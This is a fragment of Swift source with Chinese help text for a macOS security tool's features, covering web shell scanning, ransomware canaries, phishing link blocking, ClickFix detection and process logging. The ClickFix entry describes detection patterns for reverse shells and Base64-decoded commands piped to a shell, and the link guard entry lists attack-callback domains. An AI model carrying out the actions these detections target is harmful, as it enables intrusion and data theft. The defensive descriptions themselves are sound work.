                summary: "用不使用正则表达式的小型规则语言，检测 Web 应用层的恶意代码（Web Shell、混淆的注入代码、伪装成图片的 PHP、.htaccess 滥用）。开发用的 Web 文件夹也会每天扫描一次，并可手动扫描。",
                details: """
                • 规则来源：三层，即产品内置的规则、带签名的每日订阅源（仅接收；保存到 `~/Library/Application Support/RoamSwitch/web_rules.json`）以及用户自定义规则（`~/Library/Application Support/RoamSwitch/rules.d/*.json`）。用户自定义的规则文件，只有所有者为自己或 root、且组和其他人不可写时才会读取。
                • 检查所写内容：规则文件的 JSON Schema 可在设置中通过「导出 Schema」写出（`~/Library/Application Support/RoamSwitch/web_rules.schema.json`）。在编辑器中指定它，即可补全键并提示拼写错误。「检查规则文件…」会针对所选文件显示可用规则数、拼写错误（遇到未知的键会附上最接近的已知键作为建议），以及它会替换哪些现有规则。自定义规则以相同的 id 替换内置规则或订阅源规则时，设置中会作为备注而非警告显示。
                • 即时检测：对 Web 与邮件防护（feat_webmail_download_guard）所监视文件夹中保存或更改的 Web 文件，在同一次静态检查中应用。与 Linux 版不同，无法在访问前阻止，全部为事后检测（不使用 EndpointSecurity）。
                • 开发用 Web 文件夹：`~/Sites`、`/Library/WebServer/Documents`、`~/Herd`、`~/Library/Application Support/Herd`、`/Applications/MAMP/htdocs`、`~/Library/Application Support/Local`、`~/Local Sites`、软件包CVE比对的目标文件夹，以及 Web 与邮件防护的监视文件夹，每天扫描一次，也可手动扫描。每天一次的扫描不会进入 `node_modules`（依赖包）和 `.git`（监视文件夹的即时检测，以及手动指定文件夹的扫描会检查 `node_modules`）。`tests`、`fixtures` 等测试用文件夹不适用规则。
                • PHP 会话文件夹：同一次检查会读取 PHP 会话文件夹（Homebrew、MAMP、Herd 的 php.ini 中的 `session.save_path`；未指定时为 `/tmp`、`/private/var/tmp` 和临时文件夹；MAMP 的 `tmp/php`）中以 `sess_` 开头的文件。只列出文件夹内容，不深入子文件夹，也不会打开不以 `sess_` 开头的文件。在 upload_progress 的值中混入 PHP 代码的会话文件为 critical，会话值中带有 PHP 起始标签的为 high。critical 会移入隔离库，high 只通知。
                • 域名检查：设置中的「检查域名」会检查所输入域名（最多 20 个）的 SPF、DMARC、MTA-STS 和注册到期日，并参考性地显示 CAA 和 DNSSEC。默认不查询任何内容，只有输入域名并按下按钮时才会运行。这台 Mac 的 `dig` 向解析器查询 TXT、CAA、DS 和 MX 记录，`curl` 向该 TLD 注册局的 RDAP 服务器查询（先读取 IANA 的公开列表，其中不含域名），对有 MX 和 `_mta-sts` TXT 记录的域名还会向该域名自己的 mta-sts 主机查询。结果只显示在屏幕上，不保存，也不定期运行。
                • 隔离：默认只有 critical 的检测会走与其他威胁相同的流程（移入隔离库，可在「管理隔离文件」中恢复或删除）。high 只有通知、钩子和设置中的列表，不会动文件（也可改为「隔离 critical 和 high」或「不隔离（仅通知）」）。medium 和 low 仅报告，保留在通知历史中。被「排除并还原」的文件，Web 规则不会再次检测（与 ClamAV 的排除是不同的列表）。
                • 检测后钩子：把可执行文件放在 `~/Library/Application Support/RoamSwitch/hooks/post-detection`，每次检测都会运行它，并通过标准输入传入 JSON（要求所有者为自己或 root，组和其他人不可写，其上级文件夹也一样；30 秒后中止）。
                • 账户处置（默认关闭）：在设置中启用后，对于文件已被移入隔离库的检测，会禁用该文件所有者的登录 shell（保留 high 或隔离失败时不做任何事）。需要管理员密码确认，对已登录的用户、root 以及 UID 小于 501 的账户不做任何事。原来的 shell 会被记录，可在设置中恢复。
                • 局限：最大 64MB 的文件会完整检查（更大的文件检查开头和结尾各 4MB，图片只检查两端），且按固定的词语序列匹配，因此无法追踪通过拼接变量名等方式拆分的字符串。
                """,
                recommendation: "如果 Mac 上有开发用的 Web 文件夹，请启用 Pro 并保持默认设置。认为是误报的文件，从隔离库恢复后不会再被检测。"
            ),
            LocalizedEntry(
                id: "feat_event_forwarding",
                title: "事件转发（SIEM·syslog·Webhook）(Pro·默认关闭)",
                summary: "把 RoamSwitch 记录的事件和通知转发到您自己填写的目标（syslog、JSON Lines 文件、带签名的 Webhook）。默认关闭，不发送任何内容。",
                details: """
                • 发送的内容：仅有主机名、事件 ID、时间、类型、严重程度、规则、采取的措施、进程 ID 和进程名、摘要。不会发送文件内容、屏幕和输入的文字。RoamSwitch 一方没有任何目标。
                • 目标：syslog（`udp://`、`tcp://`、`tls://`；格式为 RFC 5424 或 CEF；TCP/TLS 采用带字节数或换行分隔）、JSON Lines 文件（0600，按大小轮换）、带签名的 Webhook（使用 macOS 自带的 curl；地址和 HMAC-SHA256 密钥保存在钥匙串中，通过标准输入而不是参数交给 curl）。
                • TLS：验证证书链和主机名，无法验证则不发送。可用 PEM 文件指定私有 CA，此时只信任该 CA。
                • 失败时：TCP、TLS 和 Webhook 的事件进入磁盘队列（0600，按大小和时间设上限，重启后仍保留），并以逐渐变长的间隔重发。UDP 和文件不重发。退出应用时尚未发出的事件，会为需要重发的目标保留在队列中。
                • 安全措施：进程名、命令行等攻击者可控的字符串会按各格式转义，换行等控制字符会变成 `\\xNN`，无法混入伪造的记录。
                • 设置：菜单→恶意软件防护→「事件转发(SIEM)…」。「发送测试」可在保存前确认目标。仅在 Pro 许可证有效时运行。
                • 与 Linux 版的区别：格式、设置项、重发行为和内部地址的分类相同。Linux 版的组织策略（Fleet）指定目标，Mac 版没有。
                • 拒绝内部地址：开启“不发送到内部地址（环回、局域网、链路本地、云元数据）”时，syslog 和 Webhook 的目标若是内部地址（包括 CGNAT 和唯一本地地址），则不发送。名称形式的目标在发送前解析，检查返回的所有地址，只连接已检查的地址。要发送到局域网内的 SIEM，请把它的地址或 CIDR 写入“即使是内部地址也可发送的目标”。新建设置时默认开启。由旧版本保存了目标的设置只迁移一次：在应用启动时和重新读取转发设置时，把正在使用的内部地址加入“即使是内部地址也可发送的目标”后开启，并把加入的地址记入通知历史（若在转发关闭期间迁移，则在下次开始转发时记入）。以地址书写的目标，即使转发关闭也会迁移。有以名称书写的目标时，等转发进入发送状态（开启且 Pro 有效）后再解析名称并迁移。无法解析名称时，保持关闭并通知一次，下次开始转发时再试。之后若在设置窗口中关闭，则保持关闭。
                • 暂停发送目标：每次重发的等待时间都会稍作错开。TCP、TLS 或 Webhook 目标连续 5 次发送失败时，暂停向其发送 30 秒；持续失败则暂停时间加倍（最长 10 分钟）。暂停期间的事件放入重发队列，设置窗口会显示这一情况。
                """,
                recommendation: "如果有 SIEM 或 syslog 服务器，并希望事件也保存在本机之外，请启用。仅个人使用的话保持关闭即可。"
            ),
            LocalizedEntry(
                id: "feat_ai_model_guard",
                title: "危险 AI 模型格式（Pickle / PyTorch）下载警告 (Pro)",
                summary: "当从 HuggingFace、Civitai 等下载 `.pkl` / `.pickle` / `.pt` 格式的模型文件时，警告其为加载时可执行任意代码的 Pickle 格式，并建议使用 SafeTensors / GGUF 格式。",
                details: """
                • 检测：判断在网页与邮件保护（feat_webmail_download_guard）监视范围内下载的文件扩展名。
                • 风险：Python 的 Pickle 在反序列化时可执行任意代码，因此仅加载恶意模型就可能导致感染。
                • 行为：仅发出警告通知，不隔离文件（如果 ClamAV 或静态特征检测到威胁，则照常隔离）。
                """,
                recommendation: "请勿加载来源不明的 Pickle / PyTorch 格式模型，请使用 `.safetensors` 或 `.gguf` 格式的模型。"
            ),
            LocalizedEntry(
                id: "feat_quarantine_manager",
                title: "管理隔离文件（隔离区、还原、删除、扫描排除）",
                summary: "被 ClamAV 或静态特征检测到的文件不会被删除，而是保存在隔离区中。可在「管理隔离文件」界面中查看隔离原因、还原到原位置、彻底删除或从扫描对象中排除。",
                details: """
                • 打开方式：菜单「恶意软件防护 (XProtect & ClamAV)」→「📦 管理隔离文件…」，或网页与邮件保护中的「📦 打开隔离管理器…」。
                • 保存位置：`~/Library/Application Support/RoamSwitch/Quarantine/`。原路径、威胁名称和隔离时间会作为元数据保存。除非用户明确选择「彻底删除」，文件不会消失。
                • 还原：仅在确信文件未被感染时，将其放回原位置。
                • 排除并还原：在确信是误报时，将文件放回原位置，并将该路径从今后的 ClamAV 扫描对象中排除（仅限完全一致的路径）。可在同一界面的「已从扫描中排除的路径」中点击「取消排除」撤销排除。
                • 彻底删除：经确认对话框后删除，无法撤销。
                • 可通过 MCP 工具 `get_quarantine_status` 查看隔离中的文件列表。
                """,
                recommendation: "对于没有印象的文件，请选择「彻底删除」；仅在自制脚本、开发用二进制文件等确定是误报的情况下，才使用「排除并还原」。"
            ),
            LocalizedEntry(
                id: "feat_xprotect_file_safety",
                title: "Apple XProtect 运行状态确认 & 文件/应用安全性诊断",
                summary: "显示 Apple 内置恶意软件防护 XProtect 的定义版本和运行状态，并可针对任意文件或应用，综合诊断 Apple 公证（Notarization）、签名发行者、Team ID 和下载隔离属性。免费版即可使用。",
                details: """
                • 打开方式：菜单「恶意软件防护 (XProtect & ClamAV)」→「Apple XProtect (恶意软件检测与清除)」→「查看 XProtect 运行状态…」「检查文件/应用安全性…」。
                • 诊断项目：是否经 Apple 认证（Notarized / Gatekeeper）、签名发行者、Team ID、是否带有 Web 下载隔离属性（`com.apple.quarantine`）、目标路径。
                • 用途：在首次打开获取的应用之前，可确认其是否由正规开发者签名并经过公证。
                """,
                recommendation: "对于来源不明的应用，请在启动前进行安全性诊断；若未经认证或无签名，请勿打开。"
            ),
            LocalizedEntry(
                id: "feat_dns_threat_guard",
                title: "DNS 威胁防护（拦截恶意网站与 C2） (Pro)",
                summary: "应用 Quad9、Cloudflare、AdGuard、CleanBrowsing 的安全 DNS，在 DNS 解析阶段阻止对恶意软件 C2 服务器和钓鱼网站的域名解析。",
                details: """
                • 服务商：Quad9（9.9.9.9 / 149.112.112.112）、Cloudflare Security（1.1.1.2 / 1.0.0.2）、AdGuard DNS（94.140.14.14 / 94.140.15.15，同时拦截广告与跟踪器）、CleanBrowsing Security（185.228.168.9 / 185.228.169.9）。
                • 应用策略：「仅在不可信Wi-Fi应用（推荐）」或「在所有网络中始终应用（包含信任网络）」。
                • 内部控制：特权辅助程序切换当前活动网络服务的 DNS 设置，回到受信任的网络后恢复原来的 DHCP / 手动 DNS 设置。
                • 状态显示：菜单中显示「🟢 安全DNS生效中」或「🏠 受信任网络（使用路由器默认DNS）」。未使用安全 DNS 时会显示原因(已关闭、此网络无法连接到提供商、正在使用 VPN 的 DNS、终止开关正在阻断通信等)。Mac 安全综合诊断和保护状态窗口也会显示相同的状态。
                • 连接 WireGuard VPN 时:如果配置文件中有 `DNS`,连接期间使用 VPN 的 DNS,不使用安全 DNS。能否拦截恶意网站取决于 VPN 的 DNS。菜单和保护状态窗口会显示「正在使用 VPN 的 DNS」,不发送通知。断开后会按照 DNS 威胁防护的设置自动恢复。配置中没有 `DNS` 时以及使用 Tailscale 时,会继续使用安全 DNS。
                """,
                recommendation: "为防止公共 Wi-Fi 上的伪造 DNS（DNS 劫持）和连接恶意域名，建议从 Quad9＋「仅在不可信Wi-Fi应用」开始使用。"
            ),
            LocalizedEntry(
                id: "feat_passive_link_guard",
                title: "链接保护（钓鱼连接检测与拦截：系统扩展 / 支持 DoH / 警告模式故障关闭） (Pro)",
                summary: "基于已知诈骗网站名单（威胁情报源）和品牌仿冒域名判定，无论使用何种浏览器或应用，都在本机阻止连接钓鱼和诈骗网站。通过内容过滤系统扩展运行，批准前以 /etc/hosts 黑洞（sinkhole）方式代替。",
                details: """
                • 模式：「关闭」「先询问（无回应则拦截）」「自动拦截明显的钓鱼网站（推荐）」。默认为自动拦截。可在菜单「恶意软件防护」→「链接保护（钓鱼连接检测）(Pro)」中切换。
                • 拦截对象：仅限威胁情报源中收录的域名，或用相似字符、数字、符号或连字符仿冒品牌名称等明确情况。子域名仿冒、高风险 TLD 等按警告处理。判定引擎和情报源与 Linux 版相同。品牌仿冒的判定方式：把相似字符、数字和符号换成相近的 ASCII 字母，去掉连字符等符号后，与品牌名比较。会检查主机名的所有标签，punycode（xn--）的名称会先还原为 Unicode。受保护的品牌共 51 个。品牌自身域名之下的名称，以及只有机构才能注册的域名（.go.jp, .lg.jp, .ac.jp, .ed.jp, .gov, .edu, .mil, .gov.uk, .ac.uk）之下的名称，不按品牌仿冒判定。
                • 系统扩展（推荐）：内容过滤系统扩展 `RoamSwitchLinkFilter` 检查域名解析后的 TCP 通信。除了操作系统的域名解析信息外，还会读取 TLS ClientHello 中的 SNI，因此即使浏览器使用自带的 DoH / DoT 也能判定。在拦截模式下，会阻止无法读取 SNI 的 QUIC（UDP 443），使浏览器回退到 TCP。首次使用需要在系统设置中批准。
                • JA3 指纹：对于能读取 SNI 的 TLS 连接，还会计算客户端的 JA3 哈希。威胁情报源的更新中不包含 JA3 列表，因此只按域名进行判定。
                • 安全测试回调服务器：与 interact.sh、oast.*、burpcollaborator.net、oastify.com、dnslog.cn、ceye.io 等漏洞检测工具用来确认攻击是否成功的服务器通信时，只会发出通知。在任何模式下都不会阻止或暂停该通信。
                • 警告模式（故障关闭）：暂停相应的通信，并显示「允许 / 阻止」通知和最前端面板，根据回答恢复或丢弃通信。若约 8 秒内未回答则阻断通信（阻断结果不缓存，下次访问时会再次确认）。用户选择的允许或阻止会被记住。警告模式需要系统扩展。
                • hosts 回退：在系统扩展未生效期间，拦截模式下由特权辅助程序将目标域名以 `0.0.0.0` 写入 `/etc/hosts` 的托管区段。
                • 威胁情报源：每天获取一次，仅接收（不发送标识符）。使用情报源专用的 Ed25519 密钥进行签名验证（与应用更新用的密钥分开）。关闭「自动更新」后对外通信为零，仅依靠随附数据和同形异义字检测运行。
                • 非 Pro：模式会被保存，但不会执行拦截。
                • 系统扩展等待批准超过 10 分钟后,会发送一条通知(三天最多一次)。等待期间,菜单中的链接保护项会带有 🟡 和“系统扩展等待批准”,`get_guard_status` 中的 linkGuard 为 partial(原因 system_extension_not_approved)。这期间只靠 /etc/hosts 列表运行,无法拦截使用加密 DNS(DoH)的浏览器的连接。请在“系统设置”>“通用”>“登录项与扩展”中批准。
                """,
                recommendation: "保持默认的自动拦截并批准系统扩展是最可靠的用法。如果内部工具等被误拦截，请使用通知中的「本次允许（5 分钟）」处理。"
            ),
            LocalizedEntry(
                id: "feat_link_safety_auditor",
                title: "链接安全性诊断（手动检查·Zero Telemetry）",
                summary: "在浏览器中打开可疑 URL 之前，仅在本机进行分析，根据 Unicode 同形异义字仿冒、子域名仿冒、高风险 TLD、明文 HTTP、直接使用 IP 等因素，以 100 分制诊断危险程度。免费版即可使用。",
                details: """
                • 打开方式：菜单「恶意软件防护」→「🔗 手动检查链接…」，或 MCP 工具 `audit_url_safety`。
                • 通过 MCP：工具 `audit_url_safety` 执行相同的分析，默认只在这台 Mac 上进行。在此窗口中打开「让 AI 工具（MCP 的 audit_url_safety）也检查重定向目标和邮箱的 DNS」（默认关闭）后，对 AI 交来的链接还会追踪重定向、读取证书日期并查询邮箱的 DNS，绝不连接内部地址，每分钟最多 10 次。
                • 防御化地址：可以直接粘贴威胁报告中写成 `hxxps://example[.]com` 这样的地址，分析前会先还原为原始地址。
                • 同形异义字仿冒：检测使用西里尔字母、希腊字母等进行的仿冒（Punycode / `xn--`）。
                • 子域名仿冒：分析像 `apple.com.login-verify.xyz` 这样混入知名品牌名称的结构。
                • 高风险 TLD：对 `.xyz`、`.top`、`.tk`、`.icu` 等常被一次性钓鱼网站使用的 TLD 扣分。
                • 明文 HTTP、直接使用 IP：对登录页面等未加密的 HTTP 以及裸 IP 地址 URL 发出警告。
                • 威胁情报源：如果主机（或其上级域名）在链接保护所用的同一威胁情报源中，则判定为危险，并视为链接保护会拦截的链接。比对只读取本机已有的情报源文件，不会联网。
                • 通信范围：不会将 URL 发送到外部诊断 API，因此机密 URL 和认证令牌不会传给开发者或第三方诊断服务。仅在您手动检查链接时，才会向输入的 URL 及其重定向目标发送 HEAD 请求，以确认链接指向哪里（不获取页面正文，不发送 Cookie 和 Referer）。如果重定向目标是本机或内部网络的地址（回环、私有、云元数据），则不会连接，在此停止并在界面中说明原因。检查电子邮件地址时，还会查询该域名的 MX、SPF 和 DMARC DNS 记录。
                """,
                recommendation: "对于通过邮件或聊天收到的可疑链接，请不要直接点击，先用链接安全性诊断进行确认。"
            ),
            LocalizedEntry(
                id: "feat_ransomware_canary_guard",
                title: "勒索软件诱饵文件检测 & 自主气隙隔离、进程冻结 (Pro)",
                summary: "在用户文件夹中放置隐藏的诱饵（金丝雀）文件，一旦检测到被篡改、删除或重命名，立即自动执行全面断网、拒绝来自外部的共享连接，并暂停可疑进程（SIGSTOP）。",
                details: """
                • 诱饵文件：在 `~/Library/Application Support/RoamSwitch/CanaryGuard/` 中放置 4 个，并在「文稿」「桌面」「下载」「图片」中放置以 `.roamswitch_security_canary_do_not_delete` 开头的隐藏文件。每个文件的 SHA-256 会被记录为基线。
                • 检测：同时使用基于 kqueue 的实时监视和每 60 秒一次的定期检查。同一文件的连续事件以 10 秒冷却期防止重复处理。最近 60 秒内被修改的真实文件也会被记录为「可能受影响的文件」。
                • 自动响应：① 应用程序防火墙锁定 ② 气隙隔离（通过 pf 阻断所有收发＋关闭 Wi-Fi 无线，feat_airgap_containment）③ 拒绝来自外部的文件共享（SMB）和屏幕共享连接④ 暂停（SIGSTOP）而非强制结束可疑进程 ⑤ 发送紧急通知并显示最前端的紧急弹窗。隔离期间远程登录（SSH）不会停止，由 pf 的全面阻断丢弃来自其他设备的连接。
                • 冻结的原因：由于通信已被阻断，已暂停的进程无法进一步扩大损害。如果是误报，解除时可恢复运行（SIGCONT），不会丢失数据。
                • 找回文件：紧急弹窗会显示指向 No More Ransom 和日本警察厅页面（二者汇集了免费解密工具）的链接，以及前者的二维码（隔离期间这台 Mac 无法打开）。只有部分已被分析清楚的勒索软件才有解密工具，RoamSwitch 本身不会解密文件。
                • 解除时：恢复网络和 Wi-Fi，恢复已暂停的进程，并重新生成被篡改的诱饵文件。
                • 通用检测（熵分析，Pro）：即使加密没有触碰诱饵文件，也能根据写入 `Documents`、`Desktop`、`Downloads`、`Pictures` 的文件内容检测出来。整个文件的香农熵达到 7.92 以上的文件，在 5 秒内达到 20 个以上时，会被视为大规模加密的突发。为了应对只加密文件开头、或每隔一个 4KiB 以上的块加密一次的方式，还会检查每个 4KiB 的区间：有 2 个以上区间达到 7.9 以上、且大小在 16KiB 以上的文件也会计入。压缩格式的文件头完好的文件（ZIP、PDF、JPEG 等）不在检查范围内。区间判定不用于构建产物（`.o`、`.a`、`.rlib`、`.rmeta`、`.so`、`.dylib`、`.class`、`.pyc`、`.wasm` 等）以及 `target` 文件夹内的文件。针对更小的块，还会把文件开头的 256KiB 按 256 字节切成区间：看起来像随机数的区间（7.0 以上）占全部区间的 5%～30%，并以 4 个区间以上的同一间隔（例如每 2KiB 中的 256 字节）出现 8 处以上、且大小在 16KiB 以上的文件也会计入。像 PDF 或数据库里的压缩数据那样，看起来像随机数的区间只连成一整块的文件不计入。只加密 16 字节这类更细的块的方式，两种判定都看不到。要只关闭这两种区间判定、保留整个文件的判定，请执行 `defaults write com.tetsuharu.RoamSwitch RoamSwitch.RansomwareEntropyWindowRule -bool false`。实测中，这些文件夹里的 3,531 个真实文件没有出现额外的检出。用 150 个真实文件模拟只加密开头、以及每隔一个 4KiB 以上的块加密一次的情形，整个文件的数值检出了 0～35%，区间判定检出了 100%。 256 字节的判定在一台 Mac 的 1,026,286 个普通文件（应用、库、缓存、Homebrew、开发文件夹）中没有检出，在把 150 个真实文件每 2KiB 中的 256 字节替换成随机字节的模拟中，150 个全部检出。之后 RoamSwitch 以“检测设置在应用之外被更改”向您确认时，请按“使用更改”；在此之前仍使用原来的值。
                • 通用检测的动作：勒索软件规则（如熵分析检测）只有在写入进程或其父进程运行不属于任何软件包的新代码（一天内放在临时文件夹、下载、共享文件夹、外部宗卷或缓存中的代码）时，才会暂停进程。此时会暂停运行该代码的进程、它启动的进程以及上方的交互式 shell；暂停会一直持续，直到有人恢复或结束。其他情况下不会停止任何进程：它们会断开网络（Air-Gap）并发送通知；对部分模式只做记录，也不断网。诱饵文件检测在能确定写入进程时会暂停该进程。
                • 没有完全磁盘访问权限时:RoamSwitch 读不到写入的内容,就无法确认一阵改写是不是加密。此时会记录这一阵改写(`get_incident_timeline` 中的 `record_only_content_unread`),并且每天通知一次;无论写入方的形态如何,都不会启动 Air-Gap,也不会暂停进程。要让它检查内容,请在系统设置的「隐私与安全性」→「完全磁盘访问权限」中打开 RoamSwitch。
                • 默认值：首次激活 Pro 许可证时自动开启。检测历史可通过 MCP 的 `get_canary_status` 查看。可通过菜单中的「🚨 勒索软件防御模拟测试（验证运行）…」安全地进行测试。
                • 放置数量:菜单项会显示“已放置 N/M”。一个都没放成时会带 ⚠️ 并显示原因。凭据蜜标同样如此,会统计未放置的原因(已有真实文件、存在符号链接、写入失败),并显示在 `get_honeytoken_status` 的 placement 中。
                """,
                recommendation: "为保护重要数据免受未知勒索软件侵害，请保持启用。请勿删除诱饵文件（隐藏文件）。"
            ),
            LocalizedEntry(
                id: "feat_ransomware_recovery",
                title: "勒索软件恢复（从事前快照中按文件取出）",
                summary: "为了回到加密之前的状态，RoamSwitch 会定期创建 APFS 本地快照，只把需要的文件取出并复制到其他位置。不会覆盖当前的文件。",
                details: """
                • 事前快照：与检测无关，默认每 6 小时创建一次（可选：关闭/1/3/6/12/24 小时）。检测之后创建的快照，可能已经包含被加密的文件。
                • 检测时快照：诱饵文件被触发时也会创建，但可能包含已加密的文件，不建议作为恢复来源。
                • 保留模式：当检测时快照是最新的快照时（最长 7 天），会暂停创建新的事前快照并暂停清理旧快照，避免加密前的最后一代被挤掉。
                • 取出：在菜单中选择「勒索软件恢复…」，即可把推荐快照（仍然存在的最新事前快照）中的文件或文件夹复制到 `~/RoamSwitch-Recovered/<快照ID>/`。不会覆盖已有文件，也不提供整体回滚。恢复始终由人工手动完成。
                • 写入前的副本（保管库）：保管库开启时，受保护文件夹（文稿、桌面、图片、下载）中的文件在每次被改写或删除之前，其原始内容会被复制到保管库。攻击过程中可用空间减少时，macOS 可能会删除本地快照（在虚拟机中的测量：改写量超过可用空间时，约 41 秒后）。因此，要找回文件，请先从「勒索软件恢复…」窗口上方的副本取出到 `~/RoamSwitch-Recovered/vault/`，副本不涵盖的文件再从快照中取出。快照只是辅助手段。
                • 限制：macOS 可能会在约 24 小时后自动删除本地快照（可用空间不足时更早），已经不存在的快照无法使用。取出文件需要在「完全磁盘访问权限」中允许 RoamSwitch（创建快照不需要）。
                • MCP：只读的 `get_ransomware_recovery_snapshots` 可查看列表和推荐项（无法执行恢复）。
                • Pro: 此窗口（列表与取出文件）和 MCP 工具属于 Pro 功能。快照的创建本身在非 Pro 下也会运行。
                • 创建快照失败(`tmutil localsnapshot` 失败)时,原因会显示在“勒索软件恢复…”窗口和 `get_ransomware_recovery_snapshots` 的 lastSnapshotError 中。连续失败 3 次后会发送一条通知。成功后消失。
                """,
                recommendation: "为防范勒索软件，请保持事前快照开启。发现受损后，请先断开网络，再从「推荐」的事前快照（而非检测时快照）中取出文件。"
            ),
            LocalizedEntry(
                id: "feat_runtime_threat_containment",
                title: "与 XProtect 恶意软件检测联动的自动断网 (Pro)",
                summary: "当 Apple 内置的 XProtect 实际检测到或清除恶意软件时，立即紧急全面断网。只有当 RoamSwitch 的 Endpoint Security 扩展收到 XProtect 的检测或清除事件时，才会断网。对于 Gatekeeper 拦截未签名应用的情况不会断网，也不会发出通知（保留在通知历史中）。",
                details: """
                • 信号来源：RoamSwitch 的 Endpoint Security 扩展收到的 XProtect 检测或清除事件（带有恶意软件名称、路径、签名版本和事件标识的结构化事件）。没有恶意软件名称的事件不会断网。同一事件只断网一次。
                • 扩展未运行时（尚未批准、macOS 低于 13 等）：不会断网。作为备用，通过 `/usr/bin/log stream` 读取 Gatekeeper 的判定日志，若有 XProtect 的检测结果行（带有恶意软件名称和文件），则发出显示该名称和文件的高重要度通知。仅凭日志中的一行，不会断网。扩展运行时，日志行会等待 60 秒，若没有收到事件，则发出同样的通知。
                • 阻断条件：仅当收到上述事件时，才执行气隙隔离（包括关闭 Wi-Fi 无线）。无论网络的信任级别如何都会触发。
                • 与 Gatekeeper 的区别：开发者自行构建的未签名应用被阻止启动等日常发生的 Gatekeeper 事件，不会发出通知，只保留在通知历史中。
                • 判定一致性：与手动的「Mac 安全日志审计」共享同一套分类逻辑。
                • 这不是执行前的拦截，而是「检测后立即隔离」。
                • 默认值：首次激活 Pro 许可证时自动开启（届时会提示一次已启用自动阻断）。状态可通过 MCP 的 `get_runtime_threat_status` 查看，并可通过「🚨 恶意软件检测联动 Air-Gap 模拟（功能测试）…」进行测试。所用的 Endpoint Security 扩展需要在系统设置中批准。
                """,
                recommendation: "请将其作为与 Apple 内置恶意软件防护联动的自动防御保持启用。即使在经常运行未签名自制应用的环境中，仅 Gatekeeper 的拦截也不会触发断网。"
            ),
            LocalizedEntry(
                id: "feat_clickfix_guard",
                title: "ClickFix 防护 — 检测到可疑终端命令时自动阻断 (Pro·默认关闭)",
                summary: "通过 Shell 历史记录检测「ClickFix」手法（伪造的 CAPTCHA 或错误页面诱导用户自己粘贴并执行命令），并紧急断网以阻止正在进行的多阶段攻击。",
                details: """
                • 监视对象：仅 `~/.zsh_history` 和 `~/.bash_history` 中新追加的行（已有历史记录不在范围内）。
                • 检测模式：① 已知的反向 Shell 典型命令（与静态特征检测共用）② 将 Base64 解码后的内容直接传给 Shell 或 `osascript` 的双重绕过模式。Homebrew 等正规安装程序使用的简单 `curl ... | bash` 不在检测范围内。
                • 自动响应：气隙隔离（不关闭 Wi-Fi 无线），最多 10 分钟后自动恢复。通知中会建议检查钥匙串（Keychain）、浏览器保存的密码和加密货币钱包是否安全。
                • 已知安装程序例外：如果命令中的 URL 与 rustup、Docker、Homebrew、uv(astral)、deno、bun、nvm 等已知官方安装程序一致，则只发送提示性通知（ℹ️）而不断网,避免开发者的正常安装操作被误判为气隙隔离。
                • 属于事后响应的原因：命令被记录到历史中时已经执行，但如果第二阶段下载、反向 Shell 连接、凭据外传等仍在进行中，立即断网即可阻止损害扩大。
                • Gatekeeper 无法防范的原因：只是用户的正规 Shell 按照输入内容执行，进程本身没有任何可疑之处。
                • 补充：还有在复制时即进行检测的剪贴板保护（feat_secret_leak_auditor），可覆盖粘贴到 Script Editor、Spotlight 等终端以外位置的情况。
                • 默认关闭：这是会自动断网的相对较新的启发式功能，因此需手动启用。
                • 能检测到的时间点有限:zsh 的默认设置下,执行的命令要到 shell 退出时才写入历史文件,所以要等到关闭“终端”标签页后才会被检测到(实测;“终端”设置的 `~/.zsh_sessions/*.historynew` 在 shell 运行期间也一直是空的)。在 `~/.zshrc` 中加入 `setopt INC_APPEND_HISTORY`,即可在命令执行后立刻检测到。这一限制会显示在启用对话框、菜单项和 `get_guard_status` 的说明中。
                • 粘贴前的检查和立即写入的设置:开启后,也会检查您复制的内容(只观察剪贴板的变更计数,变化时才读取文本;文本不会被保存,通知中只显示规则名和开头几个字符)。如果可能是危险的命令,会在粘贴之前通知,可用通知按钮“清空剪贴板”清除。不会自动清除或隔离,因为命令尚未执行。macOS 15.4 及以上,App 读取剪贴板需要许可;没有许可时不会读取,状态会显示“未允许检查剪贴板”。针对历史记录的延迟,可通过菜单“把立即写入历史记录的设置添加到 ~/.zshrc…”,在您同意后添加 `setopt INC_APPEND_HISTORY`(会显示要添加的行和文件,写入前把 ~/.zshrc 复制为 ~/.zshrc.roamswitch-backup,也可以还原)。
                """,
                recommendation: "如果希望防范被伪造错误页面或伪造 CAPTCHA 诱导执行命令的风险，请考虑启用。"
            ),
            LocalizedEntry(
                id: "feat_exec_recorder",
                title: "进程执行记录（eslogger，仅通知，Pro，默认关闭）",
                summary: "通过 RoamSwitch 的 Endpoint Security 扩展（无法使用时改用 Apple 自带的 /usr/bin/eslogger；macOS 13 及以上）记录这台 Mac 上启动了哪些程序，并在某次启动符合可疑组合时通知您。它不会阻止任何执行，也不会切断网络；记录只保留在这台 Mac 上。",
                details: """
                • 原理：特权辅助程序解析进程启动的行（JSON）。行有两个来源，同一时间只运行其中一个。当 RoamSwitch 的 Endpoint Security 扩展（RoamSwitchESClient）已创建并运行其客户端时（扩展已获批准，且已获得完全磁盘访问权限），读取扩展写出的、与 eslogger 同样形式的行；否则把 macOS 自带的 `/usr/bin/eslogger exec fork exit` 作为子进程运行并读取。每 5 秒检查一次状态，并自动切换。两者都是事后观察，而不是执行前拦截（执行前拦截是另一项功能）。
                • 打开文件的进程记录（可选，默认关闭，是本记录的附属选项）：在通知中显示读取过伪造凭据文件、或写入过 AI 智能体设置文件和自动启动位置的进程（PID、父进程、命令、签名）。辅助程序会再运行两个 eslogger，一个用于 `open`，一个用于 `create rename unlink clone copyfile truncate`。eslogger 无法按路径过滤，`open` 会输出 Mac 打开的所有文件，所以辅助程序只检查每一行里有没有要监视的路径，把匹配的少数几行交给沙盒中的解析进程，其余立即丢弃。保留下来的只有涉及被监视文件的事件，在内存中保存约三分钟，不写入磁盘，也不会发送到外部。它会占用 CPU：`open` 一侧在正常使用中的实测约占一个核心的 5%；创建、重命名、删除一侧的事件少得多，几乎不增加负载。辅助程序分别测量两者的负载，最近五分钟的平均值持续超过上限时，只会让超限的那一个依次停止 15 分钟、1 小时、6 小时。上限是 `open` 一侧为一个核心的 12%（可在“进程执行记录”窗口中更改），另一侧为 3%。状态和测得的负载显示在“进程执行记录”窗口中。“完全磁盘访问权限”的授权与本记录相同。无法确定进程时，通知中会写明原因（关闭、因负载暂停、尚未开始、未运行）。扩展运行时，写入侧和 `open` 侧分别判断，各自从扩展的客户端读取。扩展只把您想监视的路径上的事件传过来（按名称查找的规则，对 `open` 只适用于主文件夹、/Volumes、/private/tmp 之下）。上限按扩展为这项记录花费的 CPU 时间来衡量（不含内核一侧的开销）。
